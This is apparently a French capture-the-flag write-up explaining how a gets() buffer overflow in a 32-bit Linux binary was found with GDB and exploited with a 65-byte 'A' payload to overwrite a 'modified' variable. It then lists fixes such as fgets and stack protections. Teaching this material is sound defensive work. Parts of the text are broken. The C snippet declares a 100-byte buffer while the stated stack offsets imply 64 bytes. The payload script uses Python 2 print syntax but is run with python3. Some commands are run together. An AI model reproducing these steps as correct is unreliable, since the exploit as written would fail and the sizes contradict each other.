# Exploitation de `gets()` dans un binaire Linux 32 bits
## 🔍 Présentation

Ce document explique comment nous avons identifié et exploité une vulnérabilité classique de **débordement de tampon** causée par l'utilisation de `gets()` dans un binaire Linux 32 bits. Nous expliquons également comment corriger cette vulnérabilité en toute sécurité.

---
## 🧠 Résumé de la vulnérabilité
La fonction vulnérable se présente comme suit :

```c
char buffer[100];gets(buffer);  // 🚨 Dangereux : aucune vérification des limites
```

- `gets()` lit les entrées jusqu'à la nouvelle ligne, sans appliquer de limites de tampon.
- Un attaquant peut saisir plus de 100 octets et provoquer un débordement dans les variables adjacentes, voire renvoyer des adresses.---
## 🧪 Étapes d'exploitation
### 1. **Identifier les propriétés du binaire**

```bash
file bin
strings bin
```

Utilisé pour déterminer :
- L'architecture
- Si les symboles sont supprimés
- Les chaînes utiles (par exemple, « vous avez modifié la variable modifiée »)

---
### 2. **Désassembler avec GDB**

```bash
gdb bin(gdb) 
disassemble main
```
Repérage d'un appel à `gets()` et d'une vérification suspecte à l'aide de `test %eax, %eax`.
---
### 3. **Inspecter la disposition de la pile**

```bash
(gdb) break main
(gdb) run
(gdb) info registers
(gdb) x/32x $esp
```

Résultats :
- Le tampon commence à `esp + 0x1c`
- La variable cible (par exemple, `modified`) se trouve à `esp + 0x5c`

---
### 4. **Créer la charge utile**
Nous avons utilisé Python pour générer une charge utile qui :
- Débordement du tampon
- Écriture de `1` à l'emplacement de la variable `modified`

```bash 
touch exploit.py
echo "print 'A' * 65" > exploit.py 
```
---
### 5. **Exécuter l'exploit**
```bash
$ python3 exploit.py | ./bin
```
En cas de succès, le résultat suivant s'affiche :

```
you have changed the 'modified' variable
```
---
## 🔐 Corriger la vulnérabilité
### ✅ Remplacer « gets() » par « fgets() »
```c
char buffer[100];
fgets(buffer, sizeof(buffer), stdin);
```
### ✅ Défenses supplémentaires
- Utilisez `-fstack-protector-strong`, `-D_FORTIFY_SOURCE=2` et `-O2` pendant la compilation
- Réorganisez les variables pour placer les tampons *after* les données critiques
- Activez :  
  - NX (non exécutable) stack  
  - RELRO
  - PIE
- Évitez les fonctions dangereuses telles que `gets()` et `scanf(« %s »)` illimitée
---
## 🧼 Conclusion
Ce défi a montré un débordement de tampon classique causé par `gets()`. Nettoyez toujours les entrées utilisateur et utilisez des alternatives sûres telles que `fgets()` pour éviter les exploits.
